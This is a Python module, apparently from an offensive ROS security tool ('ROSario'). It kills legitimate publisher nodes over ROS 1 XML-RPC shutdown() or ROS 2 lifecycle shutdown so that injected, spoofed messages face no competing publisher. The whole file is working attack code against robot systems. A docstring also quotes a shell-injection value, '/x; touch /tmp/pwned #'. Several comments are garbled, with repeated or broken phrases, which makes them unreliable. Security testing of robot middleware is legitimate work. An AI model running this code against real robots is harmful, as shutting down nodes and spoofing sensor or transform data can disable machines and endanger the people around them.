"""Silence legitimate publishers on a topic BEFORE injection so the malicious payload is the only one visible in traffic (it will not compete with the real publisher or mix with it in the inspector/3D view). This is opt-in (`suppress_legit_publisher`) because it is more intrusive than injection: it takes down the real node, not just its publication on that topic.

Extracted from ros1_tf_poison / ros2_tf_poison, which used it only for /tf and /tf_static, so any injection module can reuse it with an arbitrary topic (ros1_inject, ros2_inject, ros_camera_spoof, etc.)."""
from __future__ import annotations

import re
import subprocess
import time

from .module_helpers import ROS_NAME_RE
from .xmlrpc_utils import xmlrpc_proxy

_NODE_LINE_RE = re.compile(r"Node name:\s*(\S+)")

# A rospy node XML-RPC server (SimpleXMLRPCServer) is not
# especially concurrent — during bursts of simultaneous calls (e.g.
# several modules auditing the same target at once), an individual call
# may hit a transient ConnectionRefusedError/timeout even though the
# node is healthy and responds a moment later: shutdown() may fail
# with ConnectionRefusedError while `getPid()` against the same node, a
# a second later, it would respond normally. Without a retry, this "not responding"
# able to silence publishers every time" is indistinguishable
# from an actual failure (protected node, network down) — with 3 attempts and a short backoff
# most of these false negatives resolve on their own.
_SHUTDOWN_ATTEMPTS = 3
_SHUTDOWN_BACKOFF_SECONDS = (0.3, 0.6)


def suppress_ros1_publishers(master_uri: str, topics: list[str], caller_id: str = "/rosario_suppress") -> dict[str, str]:
    """Best-effort: terminate (XML-RPC shutdown()) nodes publishing on
    any of `topics` BEFORE injection.

    Use the raw XML-RPC proxy (as in ros1_node_kill), NOT rosgraph.Master — its
    Python wrapper internally unwraps (code, msg, value) and has a
    different signature for lookupNode(); mixing them causes tuple unpacking errors."""
    master = xmlrpc_proxy(master_uri)
    results: dict[str, str] = {}
    try:
        code, msg, state = master.getSystemState(caller_id)
        if code != 1:
            return {"_error": f"getSystemState code {code}: {msg}"}
        pubs_by_topic = dict(state[0])
        targets: set[str] = set()
        for t in topics:
            targets |= set(pubs_by_topic.get(t, []))
    except Exception as e:
        return {"_error": f"could not query graph: {e}"}

    for node in targets:
        try:
            code2, _, node_uri = master.lookupNode(caller_id, node)
            if code2 != 1 or not node_uri:
                results[node] = "no-uri"
                continue
        except Exception as e:
            results[node] = f"exc:{type(e).__name__}"
            continue

        last_exc: Exception | None = None
        for attempt in range(_SHUTDOWN_ATTEMPTS):
            try:
                proxy = xmlrpc_proxy(node_uri)
                sc, smsg, _ = proxy.shutdown(caller_id, "ROSario: silencing legitimate publisher before injection")
                results[node] = "ok" if sc == 1 else f"rc={sc}:{smsg}"
                last_exc = None
                break
            except Exception as e:
                # An exception after shutdown() DID execute usually
                # means the node has exited (the connection is closed
                # response was received) — do not retry in this specific case
                # would change the result, but retrying does no harm.
                last_exc = e
                if attempt < _SHUTDOWN_ATTEMPTS - 1:
                    time.sleep(_SHUTDOWN_BACKOFF_SECONDS[min(attempt, len(_SHUTDOWN_BACKOFF_SECONDS) - 1)])
        if last_exc is not None:
            results[node] = f"exc:{type(last_exc).__name__} (after {_SHUTDOWN_ATTEMPTS} attempts)"
    return results


def _run_bash(cmd: str, env: dict, timeout: int = 10) -> tuple[str, str, int]:
    result = subprocess.run(
        ["bash", "-c", f"source /opt/ros/humble/setup.bash && {cmd}"],
        capture_output=True, text=True, timeout=timeout, env=env,
    )
    return result.stdout.strip(), result.stderr.strip(), result.returncode


def _topic_publisher_nodes(topic: str, env: dict) -> list[str]:
    """Publisher nodes for `topic` via `ros2 topic info --verbose` (there is no
    ROS 2 equivalent XML-RPC API is not available, so parse the CLI output).

    `topic` comes directly from `params.topic` (a public API field, e.g.
    from ros2_inject with suppress_legit_publisher=True) — without this
    validation, a value like "/x; touch /tmp/pwned #" was shell injection
    directly into _run_bash (critical severity)."""
    if not ROS_NAME_RE.match(topic or ""):
        return []
    out, _, rc = _run_bash(f"ros2 topic info {topic} --verbose", env)
    if rc != 0:
        return []
    # The "Publishers:" block precedes "Subscribers:" — stop there to
    # avoid confusing nodes that only subscribe to the topic with publishers.
    pub_block = out.split("Subscription count")[0]
    return _NODE_LINE_RE.findall(pub_block)


def suppress_ros2_publishers(topics: list[str], env: dict) -> dict[str, str]:
    """Best-effort: shut down (lifecycle shutdown) nodes publishing on
    any of `topics` BEFORE injection.

    Unlike ROS 1 (universal XML-RPC shutdown()), ROS 2 has no
    generic mechanism for terminating an arbitrary node remotely: only
    works if the node is lifecycle-managed (Nav2, lifecycle SLAM...). For
    for non-lifecycle nodes, report honestly that they could not be silenced."""
    nodes: set[str] = set()
    for t in topics:
        nodes |= set(_topic_publisher_nodes(t, env))

    results: dict[str, str] = {}
    for node in nodes:
        # node comes from parsing the output of `ros2 topic info --verbose`
        # (discovery), not direct client input — but a participant
        # a hostile participant could advertise a malicious node name.
        if not ROS_NAME_RE.match(node):
            continue
        out, err, rc = _run_bash(f"ros2 lifecycle get {node}", env)
        if rc != 0:
            results[node] = "non-lifecycle (could not be silenced remotely)"
            continue
        _, _, rc2 = _run_bash(f"ros2 lifecycle set {node} shutdown", env)
        results[node] = "ok" if rc2 == 0 else f"rc={rc2}"
    return results
